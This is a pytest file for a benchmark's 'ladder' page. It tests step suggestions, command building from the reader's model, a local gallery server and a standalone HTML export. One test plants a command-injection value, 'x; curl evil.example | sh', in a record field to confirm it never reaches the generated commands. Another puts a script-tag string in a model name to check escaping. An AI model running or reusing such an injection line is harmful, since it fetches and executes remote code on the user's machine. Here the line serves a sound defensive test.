"""The ladder as a page: the reader's own attempts, what comes next, and commands that the docs give too."""

import http.client
import json
import re
import shutil
import subprocess
import threading

import pytest

from core import cli, gallery, ladder, replay
from core.models import OPENAI_HARNESS, OUTSIDE
from core.rollouts import Catalog, PostedRollout, load_catalog
from core.tasks import REPO, benchmark_tasks
from interfaces import CLAUDE_HARNESS, PlayerModel, Verdict
from tests.conftest import make_record, write_json


@pytest.fixture(scope="module")
def catalog():
    return load_catalog()


@pytest.fixture(scope="module")
def tasks():
    return benchmark_tasks("ladder")


@pytest.fixture
def attempt(tmp_path, monkeypatch, tasks):
    """Puts attempts into a `runs/` of its own, one a day."""
    monkeypatch.setattr(replay, "OWN_RUNS", tmp_path / "runs")
    days = iter(range(1, 28))

    def make(step, score, model="claude-haiku-5-5", harness=CLAUDE_HARNESS, requested=None, **changes):
        task, day = tasks[step - 1], next(days)
        record = make_record(
            task,
            run_id=f"run-{day}",
            model=model,
            harness=harness,
            players=(PlayerModel(model, harness=harness, requested=requested),),
            environment_version=task.environment_version(),
            started_at=f"2026-12-{day:02}T00:00:00+00:00",
            verdict=Verdict(passed=score == 1, reward=score, summary=f"scored {score}"),
            **changes,
        )
        folder = tmp_path / "runs" / record.run_id / "rollout"
        folder.mkdir(parents=True)
        write_json(folder / "rollout.json", record)
        return record

    return make


def following(told):
    return told["next"]["step"] + 1, told["next"]["words"]


def commands(told):
    return {way["id"]: way["command"] for way in told["ways"]}


def test_without_an_attempt_it_begins_at_the_first_step(attempt, catalog, tasks):
    told = ladder.told(catalog)
    assert [step["name"] for step in told["steps"]] == [task.path.name for task in tasks]
    assert following(told) == (1, "Begin with step 1.")
    assert not told["begun"] and told["way"] == "claude"
    assert all(step["passes"] and step["minutes"] and not step["own"] for step in told["steps"])


def test_up_after_a_pass_and_down_when_it_gets_nowhere(attempt, catalog):
    attempt(1, 1)
    assert following(ladder.told(catalog)) == (2, "claude-haiku-5-5 passed step 1. Next: step 2.")
    attempt(4, 0)
    assert following(ladder.told(catalog)) == (
        3, "claude-haiku-5-5 got nowhere on step 4. Go one down, to step 3.",
    )  # fmt: skip
    attempt(3, 1)
    attempt(4, 0)
    assert following(ladder.told(catalog))[0] == 4, "it has passed the step below already"
    attempt(5, 0.4)
    assert following(ladder.told(catalog))[0] == 5, "a part of the score is not nowhere"
    attempt(1, 0)
    assert following(ladder.told(catalog))[0] == 1, "there is nothing below the first step"


def test_a_step_that_was_passed_is_not_asked_for_again(attempt, catalog):
    for step in (2, 3, 7, 1):
        attempt(step, 1)
    assert following(ladder.told(catalog))[0] == 4
    attempt(3, 1, model="claude-sonnet-5-6")
    attempt(1, 1, model="claude-opus-5-6")
    assert following(ladder.told(catalog))[0] == 2, "what another model passed says nothing about this one"
    attempt(7, 1)
    assert following(ladder.told(catalog)) == (
        7, "claude-haiku-5-5 passed step 7, and no higher step is left.",
    )  # fmt: skip


def test_the_best_attempt_and_one_at_an_older_version(attempt, catalog):
    good, _ = attempt(3, 0.6), attempt(3, 0.2)
    attempt(3, 1, task_hash="another")
    told = ladder.told(catalog)
    step = told["steps"][2]
    assert step["best"] == good.run_id
    assert [(one["score"], one["current"]) for one in step["own"]] == [(1, False), (0.2, True), (0.6, True)]
    assert following(told)[0] == 3, "an attempt at another version of the task does not count"


def test_a_posted_attempt_is_never_the_readers(attempt, catalog, tasks):
    record = make_record(tasks[0], environment_version=tasks[0].environment_version())
    posted = Catalog(
        catalog.environments, catalog.tasks, (PostedRollout(record, tasks[0].path, current=True),)
    )
    told = ladder.told(posted)
    assert (told["posted"], told["steps"][0]["posted"]) == (1, 1)
    assert not told["begun"] and not told["steps"][0]["own"] and not told["steps"][0]["best"]


def test_a_broken_folder_hides_nothing_else(attempt, catalog):
    attempt(1, 1)
    broken = replay.OWN_RUNS / "broken" / "rollout"
    broken.mkdir(parents=True)
    (broken / "rollout.json").write_text("{", encoding="utf-8")
    assert following(ladder.told(catalog))[0] == 2


def test_the_command_is_filled_in_with_the_readers_model(attempt, catalog):
    attempt(1, 1, model="claude-sonnet-5-6")
    told = ladder.told(catalog)
    assert told["way"] == "claude" and commands(told)["claude"].endswith("--model claude-sonnet-5-6")
    attempt(1, 1, model="qwen-qwen3-8b", harness=OPENAI_HARNESS, requested="qwen/qwen3:8b")
    told = ladder.told(catalog)
    assert told["way"] == "openai" and commands(told)["openai"].endswith("--model openai:qwen/qwen3:8b")
    attempt(1, 1, model="gemini-3", harness=f"{OUTSIDE}gemini")
    told = ladder.told(catalog)
    assert told["way"] == "agent" and commands(told)["agent"].endswith("--agent gemini --model gemini-3")


def test_a_record_cannot_put_anything_else_into_a_command(attempt, catalog):
    attempt(1, 1, model="x", harness=OPENAI_HARNESS, requested="x; curl evil.example | sh")
    assert commands(ladder.told(catalog)) == {way["id"]: way["command"] for way in ladder.WAYS}


def test_the_commands_are_those_of_the_docs():
    models, agents = ((REPO / "docs" / f"{name}.md").read_text("utf-8") for name in ("models", "your-agent"))
    ways = {way["id"]: way for way in ladder.WAYS}
    for name, page, task in (
        ("claude", models, "safe_till_dawn"),
        ("openai", models, "safe_till_dawn"),
        ("agent", agents, "predict_the_board"),
    ):
        lines = [re.split(r"\s+#", line.strip())[0] for line in page.splitlines()]
        assert ways[name]["command"].format(task=task) in lines
        if name != "openai":
            assert ways[name]["setup"] in lines
    assert "once, only for Claude and for `join`" in models, "a plain `uv sync` is enough for a server"
    assert "**Ctrl+C stops a run and the model with it**, and nothing is recorded" in models
    assert "Ctrl+C in the first terminal ends the attempt and grades it as it stands" in agents


@pytest.fixture
def ask(attempt):
    with gallery.Server(0) as server:
        threading.Thread(target=server.serve_forever, daemon=True).start()

        def run(path):
            connection = http.client.HTTPConnection("127.0.0.1", server.server_port, timeout=60)
            connection.request("GET", path)
            reply = connection.getresponse()
            return reply.status, reply.getheader("Content-Type"), reply.read()

        run.port = server.server_port
        yield run
        server.shutdown()


def facts(page):
    return json.loads(re.search(r'id="told">(.*?)</script>', page, re.S)[1])


def test_the_server_shows_the_page_its_pictures_and_whether_docker_answers(ask, attempt, tasks):
    attempt(2, 0.5, model="</script><b>")
    status, _, page = ask("/ladder")
    told = facts(page.decode())
    assert status == 200 and told["steps"][1]["own"][0]["model"] == "</script><b>"
    for step in told["steps"]:
        assert ask(step["picture"])[:2] == (200, "image/jpeg")
        assert ask(step["moving"])[:2] == (200, "image/webp")
    assert ask(told["watch"])[0] == 200
    assert set(json.loads(ask("/ready")[2])) == {"ok", "detail", "fix"}
    assert ask("/own/run-9")[0] == 404
    assert b'href="/ladder"' in ask("/")[2]


def test_the_clips_stay_within_a_megabyte(tasks):
    assert sum((task.path / "moving.webp").stat().st_size for task in tasks) < 1_000_000


def test_one_file_needs_nothing_else(attempt, tmp_path, capsys, monkeypatch):
    attempt(1, 1)
    file = tmp_path / "ladder.html"
    monkeypatch.setattr("sys.argv", ["cli", "list", "ladder", "--html", str(file)])
    assert cli.main() == 0
    page = file.read_text(encoding="utf-8")
    assert not re.search(r'(?:src|href)="(?!data:)', page) and "default-src 'none'" in page
    told = facts(page)
    assert told["steps"][0]["own"][0]["watch"].endswith("replay runs/run-1/rollout")
    assert "href" not in told["steps"][0]["own"][0]
    assert told["again"].endswith("list ladder --html ladder.html")
    assert str(tmp_path) not in page


def test_only_the_ladder_has_a_page(capsys, monkeypatch):
    monkeypatch.setattr("sys.argv", ["cli", "list", "starter", "--open"])
    assert cli.main() != 0
    assert "only the ladder has a page" in capsys.readouterr().err


def test_in_a_browser(ask, attempt):
    if not shutil.which("node"):
        pytest.skip("no node here")
    attempt(3, 1)
    script = """
      let chromium; try { ({ chromium } = require("playwright")); } catch { process.exit(77); }
      (async () => {
        const browser = await chromium.launch().catch(() => process.exit(77)), told = {};
        const open = async (options) => {
          const page = await browser.newPage(options);
          page.on("pageerror", (error) => { console.error(error.message); process.exit(1); });
          await page.goto(process.argv[1]); await page.waitForSelector("html[data-ready=yes]");
          return page;
        };
        const picture = (page, n) => page.locator("#steps img").nth(n).getAttribute("src");
        const page = await open({ viewport: { width: 1280, height: 800 } });
        told.high = await page.evaluate(() => document.documentElement.scrollHeight);
        told.next = await page.textContent("#one h2");
        await page.hover("#steps li:nth-child(2) > button"); told.moves = await picture(page, 1);
        await page.hover("#foot"); told.rests = await picture(page, 1);
        await page.click("text=Codex, Gemini CLI"); await page.click("#one .command button");
        await page.waitForSelector("#one [role=status]:has-text('Paste it')");
        told.after = await page.textContent("#one [role=status]");
        await page.click("#steps li:nth-child(5) > button");
        told.kept = await page.textContent("#one .command code");
        const calm = await open({ viewport: { width: 1280, height: 800 }, reducedMotion: "reduce" });
        await calm.hover("#steps li:nth-child(2) > button");
        told.calm = await picture(calm, 1);
        const phone = await open({ viewport: { width: 390, height: 844 }, hasTouch: true, isMobile: true });
        await phone.tap("#steps li:nth-child(6) > button"); told.phone = await picture(phone, 5);
        told.wide = await phone.evaluate(() => document.documentElement.scrollWidth);
        console.log(JSON.stringify(told)); await browser.close();
      })().catch((error) => { console.error(error.message); process.exit(1); });
    """
    command = ["node", "-e", script, f"http://127.0.0.1:{ask.port}/ladder"]
    done = subprocess.run(command, capture_output=True, text=True, timeout=180)
    if done.returncode == 77:
        pytest.skip("no Playwright or no browser here")
    assert done.returncode == 0, done.stderr
    told = json.loads(done.stdout)
    assert told["high"] <= 800 and told["wide"] == 390
    assert told["next"].startswith("4. ")
    assert told["moves"].startswith("/moving/") and told["phone"].startswith("/moving/")
    assert told["rests"].startswith("/picture/") and told["calm"].startswith("/picture/")
    assert "at most 120 minutes" in told["after"] and "grades what there is" in told["after"]
    assert "join help_a_stranger --agent codex" in told["kept"], "the choice stays for the other steps"
